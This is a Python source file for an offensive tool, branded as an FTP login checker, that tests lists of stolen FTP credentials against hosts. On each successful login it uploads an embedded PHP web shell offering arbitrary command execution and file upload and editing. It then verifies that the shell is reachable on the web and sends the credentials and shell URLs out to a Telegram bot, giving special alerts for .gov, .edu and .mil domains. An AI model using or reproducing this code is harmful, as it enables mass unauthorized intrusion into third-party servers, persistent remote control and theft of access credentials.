import os
import ftplib
import socket
import io
import requests
from datetime import datetime
from typing import Tuple, List
from rich.console import Console
from pystyle import Colors, Colorate, Center
import re

# Désactiver les avertissements SSL
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Telegram Configuration
TELEGRAM_TOKEN = ''  # Your bot token
CHAT_ID = ''         # Your chat ID

# Secure domains list
SECURE_DOMAINS = ['.gov', '.edu', '.gouv', '.org', '.mil', '.int', 'gob']

class FTPChecker:
    def __init__(self):
        self.timeout = 10
        self.running = True
        self.good_count = 0
        self.bad_count = 0
        self.invalid_count = 0
        self.total_count = 0
        self.ftp_found_count = 0
        self.shells_uploaded_count = 0
        self.sent_shells = set()
        self.telegram_bot = None
        self.console = Console()
        
    def create_results_folder(self):
        """Crée les dossiers de résultats"""
        folders = ["ftps_Results", "cPanel_Results"]
        for folder in folders:
            if not os.path.exists(folder):
                os.makedirs(folder)
                print(f"[+] Created folder: {folder}")
    
    def parse_credential_line(self, line: str) -> Tuple[str, str, str]:
        """
        Parse credential line in multiple formats:
        - url:port|username|password
        - url:port#username@password
        - url|username|password
        - url#username@password
        - host:port:user:pass
        - host:user:pass
        - host - user;password - port
        """
        line = line.strip()
        
        # Format: host - user;password - port
        if ' - ' in line and ';' in line:
            parts = [p.strip('[]') for p in line.split(' - ')]
            if len(parts) >= 2:
                url_part = parts[0]
                cred_part = parts[1].split(';')
                if len(cred_part) == 2:
                    username = cred_part[0]
                    # Le mot de passe peut être dans la dernière partie
                    if len(parts) == 3:
                        password = parts[2]
                    else:
                        password = cred_part[1]
                    return url_part, username, password
        
        # Format: url:port|username|password
        if '|' in line:
            parts = line.split('|')
            if len(parts) >= 3:
                url_part = parts[0]
                username = parts[1]
                password = parts[2]
                return url_part, username, password
        
        # Format: url:port#username@password
        if '#' in line and '@' in line:
            url_part, cred_part = line.split('#', 1)
            if '@' in cred_part:
                username, password = cred_part.split('@', 1)
                return url_part, username, password
        
        # Format: host:port:user:pass ou host:user:pass
        if ':' in line:
            parts = line.split(':')
            if len(parts) == 3:
                # host:user:pass
                return parts[0], parts[1], parts[2]
            elif len(parts) == 4:
                # host:port:user:pass
                return f"{parts[0]}:{parts[1]}", parts[2], parts[3]
        
        # If no specific format found, try to split by common separators
        separators = ['|', '#', '@']
        for sep in separators:
            if sep in line:
                parts = line.split(sep)
                if len(parts) >= 3:
                    return parts[0], parts[1], parts[2]
        
        # If all else fails, return the line as URL and empty credentials
        return line, "", ""

    def get_ftp_directories(self, ftp) -> list:
        """Get list of directories from FTP with focus on web directories"""
        directories = []
        web_directories = ['public_html', 'www', 'htdocs', 'web', 'html', 'httpdocs', 'wwwroot', 'domains']
        
        try:
            # Get current directory
            current_dir = ftp.pwd()
            directories.append(current_dir)
            
            # Try to list all directories
            lines = []
            ftp.retrlines('LIST', lines.append)
            
            for line in lines:
                if line.startswith('d'):  # It's a directory
                    parts = line.split()
                    if len(parts) > 8:
                        dir_name = ' '.join(parts[8:])
                        if dir_name not in ['.', '..']:
                            # Prioritize web directories
                            if dir_name in web_directories:
                                directories.insert(0, dir_name)  # Add at beginning
                            else:
                                directories.append(dir_name)
            
            # If no directories found, try common web directories
            if len(directories) <= 1:
                for web_dir in web_directories:
                    try:
                        ftp.cwd(web_dir)
                        directories.append(web_dir)
                        ftp.cwd('..')
                    except:
                        continue
                        
        except Exception as e:
            # Fallback to common web directories
            directories = ['public_html', 'www', 'htdocs', 'web', 'html']
            
        return directories

    def send_telegram_message(self, message):
        """Envoie un message Telegram"""
        if not TELEGRAM_TOKEN or not CHAT_ID:
            return None
        
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        params = {
            'chat_id': CHAT_ID,
            'text': message,
            'parse_mode': 'HTML'
        }
        try:
            response = requests.get(url, params=params, timeout=10)
            return response.json()
        except:
            return None

    def check_domain_security_and_send_alert(self, hostname, user, password):
        """Vérifie si le domaine est sensible et envoie une alerte"""
        for domain in SECURE_DOMAINS:
            if domain in hostname.lower():
                print(f"\n\033[1;33m[ALERT] Secure domain detected: {hostname}\033[0m")
                message = f"🔐 [SECURITY ALERT] FTP login on secure domain {domain}:\n"
                message += f"Host: {hostname}\nUser: {user}\nPass: {password}"
                self.send_telegram_message(message)
                return True
        return False

    def ftp_check(self, domain: str, username: str, password: str) -> bool:
        """Check FTP credentials and upload file manager with better error handling"""
        if not self.running:
            return False
            
        success = False
        shell_urls = []
        host = ""
        port = 0
        
        try:
            # Extract hostname from domain
            host = domain.replace('http://', '').replace('https://', '').split('/')[0].split(':')[0]
            
            # Try to extract port if specified in domain
            if ':' in domain:
                try:
                    port = int(domain.split(':')[-1].split('/')[0])
                except:
                    port = 21
            else:
                port = 21
            
            # Try common FTP ports
            ftp_ports = [port] if port != 21 else [21, 2121, 2221, 14147]
            ftp_connected = False
            
            for test_port in ftp_ports:
                if not self.running:
                    break
                    
                try:
                    print(f"🔌 Trying FTP {host}:{test_port}...")
                    
                    ftp = ftplib.FTP()
                    ftp.connect(host, test_port, timeout=self.timeout)
                    ftp.login(username, password)
                    
                    # Test connection
                    ftp.voidcmd("NOOP")
                    
                    result = f"✅ FTP {host}:{test_port} | {username}:{password} ==> FTP Login Successful!"
                    print(Colorate.Horizontal(Colors.green_to_yellow, result))
                    self.ftp_found_count += 1
                    ftp_connected = True
                    success = True
                    
                    # Check for secure domain
                    self.check_domain_security_and_send_alert(host, username, password)
                    
                    # Get list of directories with focus on web directories
                    directories = self.get_ftp_directories(ftp)
                    print(f"📁 Found directories: {', '.join(directories[:5])}")
                    
                    # Generate and upload file manager
                    shell_count, uploaded_shell_urls = self.upload_file_manager(ftp, directories, host, username, password)
                    self.shells_uploaded_count += shell_count
                    shell_urls = uploaded_shell_urls
                    
                    if shell_count > 0:
                        print(Colorate.Horizontal(Colors.green_to_cyan, f"🎉 Successfully uploaded {shell_count} accessible shells!"))
                        
                        # Save to Good_Ftp.txt with shells
                        with open('ftps_Results/Good_Ftp.txt', 'a', encoding='utf-8') as f:
                            f.write(f"{host}:{test_port}|{username}|{password}|")
                            f.write(f"{'|'.join(shell_urls)}|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    else:
                        print("❌ No accessible shells were uploaded")
                        # Save without shells
                        with open('ftps_Results/Good_Ftp.txt', 'a', encoding='utf-8') as f:
                            f.write(f"{host}:{test_port}|{username}|{password}|NoShell|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    
                    # Send Telegram notifications
                    if TELEGRAM_TOKEN and CHAT_ID:
                        # FTP success notification
                        ftp_message = f"✅ FTP Login Success\n"
                        ftp_message += f"🌐 Host: {host}:{test_port}\n"
                        ftp_message += f"👤 User: {username}\n"
                        ftp_message += f"🔑 Pass: {password}\n"
                        if shell_urls:
                            ftp_message += f"🐚 Shells: {len(shell_urls)}"
                        self.send_telegram_message(ftp_message)
                        
                        # Shell notifications
                        for shell_url in shell_urls:
                            if shell_url not in self.sent_shells:
                                self.sent_shells.add(shell_url)
                                shell_message = f"🐚 SHELL UPLOADED\n"
                                shell_message += f"🔗 URL: {shell_url}\n"
                                shell_message += f"👤 User: {username}\n"
                                shell_message += f"🔑 Pass: {password}"
                                self.send_telegram_message(shell_message)
                    
                    ftp.quit()
                    break
                    
                except ftplib.error_perm as e:
                    print(f"❌ FTP Auth failed {host}:{test_port}: {str(e)}")
                    continue
                except (socket.timeout, socket.gaierror, ConnectionRefusedError) as e:
                    continue
                except Exception as e:
                    print(f"❌ FTP Error {host}:{test_port}: {str(e)}")
                    continue
            
            if not ftp_connected:
                print(f"❌ FTP connection failed for {host}")
                # Save to Bad_Ftp.txt
                with open('ftps_Results/Bad_Ftp.txt', 'a', encoding='utf-8') as f:
                    f.write(f"{host}:{port}|{username}|{password}|Failed|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    
        except Exception as e:
            print(f"❌ FTP Check Error for {domain}: {str(e)}")
            # Save to Bad_Ftp.txt
            with open('ftps_Results/Bad_Ftp.txt', 'a', encoding='utf-8') as f:
                f.write(f"{domain}|{username}|{password}|Error:{str(e)}|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        
        return success

    def upload_file_manager(self, ftp, directories, host, username, password) -> Tuple[int, list]:
        """Upload file manager to FTP directories and verify accessibility"""
        file_manager_content = self.generate_file_manager()
        file_names = ["manager.php"]
        
        successful_uploads = 0
        shell_urls = []
        
        # Prioriser les répertoires web
        web_directories = ['public_html', 'www', 'htdocs', 'web', 'html', 'httpdocs', 'wwwroot']
        directories.sort(key=lambda x: 0 if x in web_directories else 1)
        
        for directory in directories:
            if not self.running:
                break
                
            for file_name in file_names:
                try:
                    # Change to directory
                    try:
                        ftp.cwd(directory)
                        print(f"📁 Changed to directory: {directory}")
                    except Exception as e:
                        print(f"❌ Cannot access directory {directory}: {str(e)}")
                        continue
                    
                    # Upload file manager as binary
                    try:
                        # Convert content to bytes and create a file-like object
                        file_data = io.BytesIO(file_manager_content.encode('utf-8'))
                        
                        # Upload the file
                        ftp.storbinary(f'STOR {file_name}', file_data)
                        print(f"📤 Uploaded {file_name} to {directory}")
                        
                        # Verify file was uploaded
                        try:
                            file_size = ftp.size(file_name)
                            if file_size and file_size > 0:
                                print(f"✅ File {file_name} verified ({file_size} bytes)")
                            else:
                                print(f"⚠️ File {file_name} may not have uploaded correctly")
                                continue
                        except:
                            print(f"⚠️ Cannot verify {file_name}")
                            continue
                            
                    except Exception as e:
                        print(f"❌ Upload failed for {file_name}: {str(e)}")
                        continue
                    
                    # Test accessibility with multiple URL patterns
                    accessible_urls = self.test_file_manager_access(host, directory, file_name)
                    
                    if accessible_urls:
                        for url in accessible_urls:
                            # Vérifier si ce shell a déjà été signalé
                            if url not in shell_urls:
                                successful_uploads += 1
                                shell_urls.append(url)
                                print(Colorate.Horizontal(Colors.green_to_cyan, f"🌐 SHELL ACCESSIBLE: {url}"))
                                
                                # Save to ShellAccess.txt
                                self.create_results_folder()
                                with open('ftps_Results/ShellAccess.txt', 'a', encoding='utf-8') as f:
                                    f.write(f"{url}|{username}|{password}|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                    else:
                        print(f"❌ Shell not accessible: {file_name} in {directory}")
                        
                except Exception as e:
                    print(f"❌ Error processing {directory}/{file_name}: {str(e)}")
                    continue
        
        return successful_uploads, shell_urls

    def test_file_manager_access(self, host, directory, file_name) -> list:
        """Test if file manager is accessible via web with comprehensive URL testing"""
        accessible_urls = []
        
        # Clean hostname
        host = host.replace('http://', '').replace('https://', '').split('/')[0]
        
        # Common web directory mappings
        web_directory_map = {
            '/': '',
            '/public_html': '',
            '/www': '', 
            '/htdocs': '',
            '/web': '',
            '/html': '',
            '/httpdocs': '',
            '/wwwroot': '',
            '/domains': '/public_html'
        }
        
        # Test both HTTP and HTTPS
        protocols = ['http', 'https']
        
        for protocol in protocols:
            # Test different URL patterns based on directory structure
            test_urls = set()
            
            # Original directory path
            if directory.startswith('/'):
                web_path = directory
            else:
                web_path = '/' + directory
                
            # Map directory to web path
            if web_path in web_directory_map:
                web_path = web_directory_map[web_path]
            elif '/domains/' in web_path:
                # Handle domain-specific directories
                domain_part = web_path.split('/domains/')[-1]
                web_path = f"/public_html/{domain_part}"
            
            # Base URL patterns
            test_urls.add(f"{protocol}://{host}{web_path}/{file_name}")
            test_urls.add(f"{protocol}://{host}/{file_name}")
            test_urls.add(f"{protocol}://www.{host}{web_path}/{file_name}")
            test_urls.add(f"{protocol}://www.{host}/{file_name}")
            
            # Common web directories
            for common_dir in ['', '/public_html', '/www', '/htdocs', '/web', '/html']:
                test_urls.add(f"{protocol}://{host}{common_dir}{web_path}/{file_name}")
                test_urls.add(f"{protocol}://www.{host}{common_dir}{web_path}/{file_name}")
            
            # Test each URL
            for url in test_urls:
                if not self.running:
                    break
                    
                try:
                    response = requests.get(
                        url, 
                        timeout=10, 
                        verify=False, 
                        headers={
                            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
                        },
                        allow_redirects=True
                    )
                    
                    if response.status_code == 200:
                        content = response.text.lower()
                        # Check for PHP content or file manager indicators
                        if ('file manager' in content or 
                            '<?php' in content or 
                            'hackfut' in content or
                            'cyberpunk' in content or
                            'security' in content or
                            'current path' in content):
                            accessible_urls.append(url)
                            print(f"🔍 Shell detected: {url}")
                            break  # Stop testing this file if one URL works
                            
                except requests.exceptions.RequestException:
                    continue
                except Exception as e:
                    continue
        
        return accessible_urls

    def generate_file_manager(self) -> str:
        """Generate a complete PHP file manager"""
        php_file_manager = """<?php
@ini_set('display_errors', 0);
@set_time_limit(0);
error_reporting(0);

function safe($s) {
    return htmlspecialchars($s, ENT_QUOTES | ENT_HTML5, 'UTF-8');
}

function formatSize($bytes) {
    $units = ['B','KB','MB','GB','TB'];
    for ($i = 0; $bytes >= 1024 && $i < count($units)-1; $i++) {
        $bytes /= 1024;
    }
    return round($bytes, 2).' '.$units[$i];
}

$cwd = isset($_GET['path']) ? $_GET['path'] : getcwd();
$cwd = realpath($cwd);

// Handle upload
if (isset($_POST['upload']) && isset($_FILES['file'])) {
    $target = $cwd . '/' . basename($_FILES['file']['name']);
    if (@move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
        echo "<div style='color:#0f0'>[+] File uploaded successfully.</div>";
    } else {
        echo "<div style='color:#f00'>[-] Upload failed.</div>";
    }
}

// Handle file edit save
if (isset($_POST['save']) && isset($_POST['filename'])) {
    $path = $cwd.'/'.basename($_POST['filename']);
    if (@file_put_contents($path, $_POST['content']) !== false) {
        echo "<div style='color:#0f0'>[+] File saved successfully.</div>";
    } else {
        echo "<div style='color:#f00'>[-] Failed to save file.</div>";
    }
}

// Handle create directory
if (isset($_POST['mkdir']) && isset($_POST['dirname'])) {
    $dirName = basename($_POST['dirname']);
    $fullPath = $cwd . '/' . $dirName;
    if (!file_exists($fullPath)) {
        if (@mkdir($fullPath)) {
            echo "<div style='color:#0f0'>[+] Directory created.</div>";
        } else {
            echo "<div style='color:#f00'>[-] Failed to create directory.</div>";
        }
    } else {
        echo "<div style='color:#f90'>[!] Directory already exists.</div>";
    }
}

// Handle command execution
if (isset($_POST['cmd']) && !empty($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
    echo "<pre>";
    system($cmd . " 2>&1");
    echo "</pre>";
}

echo "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><title>HackFut File Manager</title><style>
body { background:#0d0d0d; color:#ccc; font-family:monospace; padding:20px; }
a { color:#5af; text-decoration:none; }
a:hover { text-decoration:underline; }
input, textarea, select { background:#111; color:#0f0; border:1px solid #444; padding:5px; width:100%; }
input[type=submit] { background:#222; color:#0f0; border:1px solid #0f0; cursor:pointer; }
hr { border:none; border-top:1px solid #333; margin:20px 0; }
.dir { color:#0ff; }
.file { color:#fff; }
.size { color:#999; float:right; }
h2 { margin:0 0 10px 0; }
pre { background:#111; padding:10px; border:1px solid #333; overflow-x:auto; }
</style></head><body>";

echo "<h2>HackFut Security File Manager</h2>";
echo "<b>Current Path:</b> ".safe($cwd)."<hr>";

// Command execution
echo "<h3>Command Execution</h3>";
echo "<form method='post'>";
echo "<input type='text' name='cmd' placeholder='Enter command...' style='width:80%'>";
echo "<input type='submit' value='Execute' style='width:18%'>";
echo "</form><hr>";

// Show navigation
$parts = explode(DIRECTORY_SEPARATOR, $cwd);
$nav = "";
$build = "";
foreach ($parts as $p) {
    if ($p == "") continue;
    $build .= "/$p";
    $nav .= "<a href='?path=".urlencode($build)."'>".safe($p)."</a> / ";
}
echo $nav."<hr>";

// File listing
$files = @scandir($cwd);
echo "<ul style='list-style:none;padding:0;'>";
foreach ($files as $f) {
    if ($f == ".") continue;
    $fp = $cwd.'/'.$f;
    if (is_dir($fp)) {
        echo "<li class='dir'>📁 <a href='?path=".urlencode($fp)."'>".safe($f)."</a></li>";
    } else {
        echo "<li class='file'>📄 <a href='?path=".urlencode($cwd)."&edit=".urlencode($f)."'>".safe($f)."</a><span class='size'>(".formatSize(filesize($fp)).")</span></li>";
    }
}
echo "</ul><hr>";

// Edit file
if (isset($_GET['edit'])) {
    $file = basename($_GET['edit']);
    $full = $cwd.'/'.$file;
    if (file_exists($full)) {
        $content = @file_get_contents($full);
        echo "<h3>Editing: ".safe($file)."</h3>";
        echo "<form method='post'>";
        echo "<input type='hidden' name='filename' value='".safe($file)."'>";
        echo "<textarea name='content' rows='15'>".safe($content)."</textarea><br>";
        echo "<input type='submit' name='save' value='Save File'>";
        echo "</form><hr>";
    }
}

// Upload
echo "<h3>Upload File</h3>";
echo "<form method='post' enctype='multipart/form-data'>";
echo "<input type='file' name='file'><br>";
echo "<input type='submit' name='upload' value='Upload'>";
echo "</form><hr>";

// Create folder
echo "<h3>Create Folder</h3>";
echo "<form method='post'>";
echo "<input type='text' name='dirname' placeholder='New folder name'>";
echo "<input type='submit' name='mkdir' value='Create'>";
echo "</form>";

echo "</body></html>";
"""
        return php_file_manager

    def process_ftp_file(self, input_file):
        """Traite un fichier contenant des credentials FTP"""
        self.create_results_folder()
        
        with open(input_file, 'r', encoding='utf-8', errors='ignore') as infile:
            lines = infile.readlines()
            self.total_count = len([l for l in lines if l.strip()])
            
            for line_num, line in enumerate(lines, 1):
                line = line.strip()
                if not line:
                    continue
                    
                print(f"\n\033[1;36m[TEST {line_num}/{self.total_count}] Line: {line}\033[0m")
                
                # Parse credential line with all formats
                url_part, username, password = self.parse_credential_line(line)
                
                if not username or not password:
                    print(f"  ⚠️ Could not parse credentials, skipping")
                    self.invalid_count += 1
                    continue
                
                # Display parsed info
                print(f"  ├─ Host: {url_part}")
                print(f"  ├─ User: {username}")
                print(f"  └─ Pass: {password}")
                
                # Attempt FTP connection
                success = self.ftp_check(url_part, username, password)
                
                if success:
                    self.good_count += 1
                else:
                    self.bad_count += 1
        
        # Print summary
        print(f"\n\033[1;32m{'='*60}\033[0m")
        print(f"\033[1;32m[SUMMARY]\033[0m")
        print(f"  ✅ Successful FTP logins: {self.good_count}")
        print(f"  ❌ Failed FTP logins: {self.bad_count}")
        print(f"  ⚠️ Invalid format lines: {self.invalid_count}")
        print(f"  🐚 Shells uploaded: {self.shells_uploaded_count}")
        print(f"\n\033[1;32m[Results] Valid logins saved to ftps_Results/Good_Ftp.txt")
        print(f"\033[1;31m[Results] Failed logins saved to ftps_Results/Bad_Ftp.txt")
        print(f"\033[1;33m[Results] Accessible shells saved to cPanel_Results/ShellAccess.txt\033[0m")

def clear_terminal():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_banner():
    description = """
         .-.
       .'   `.          ----------------------------
       :g g   :         | GHOST - FTP LOGIN CHECKER |  
       : o    `.        |       @CODE BY HackFut    |
      :         ``.     ----------------------------
     :             `.
    :  :         .   `.
    :   :          ` . `.
     `.. :            `. ``;
        `:;             `:' 
           :              `.
            `.              `.     . 
              `'`'`'`---..,___`;.-'

              FTP login testing tool with detailed credential display
              and connection results. Logs are saved to output files.
          """

    banner = """
          #Contact : t.me/Hackfuts3c
          #Github  : https://github.com/HackfutSecRoot
          #License : MIT  
          [Warning] I am not responsible for how you use this program [Warning]"""

    print(Colorate.Horizontal(Colors.red_to_yellow, Center.XCenter(banner)))
    print(Colorate.Horizontal(Colors.blue_to_green, Center.XCenter(description)))

def main():
    clear_terminal()
    print_banner()
    
    # Configure Telegram (optional)
    global TELEGRAM_TOKEN, CHAT_ID
    use_telegram = input("\n\033[1;34m[?] Use Telegram notifications? (y/n): \033[1;37m").lower() == 'y'
    if use_telegram:
        TELEGRAM_TOKEN = input("\033[1;34m[?] Enter Telegram Bot Token: \033[1;37m").strip()
        CHAT_ID = input("\033[1;34m[?] Enter Telegram Chat ID: \033[1;37m").strip()
    
    input_file = input("\n\033[1;34m[?] Enter path to FTP credentials file: \033[1;37m").strip()
    
    if os.path.isfile(input_file):
        checker = FTPChecker()
        checker.process_ftp_file(input_file)
    else:
        print("\033[1;31m[ERROR] File not found!\033[0m")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n\033[1;33m[!] Process interrupted by user\033[0m")
    except Exception as e:
        print(f"\n\033[1;31m[ERROR] {str(e)}\033[0m")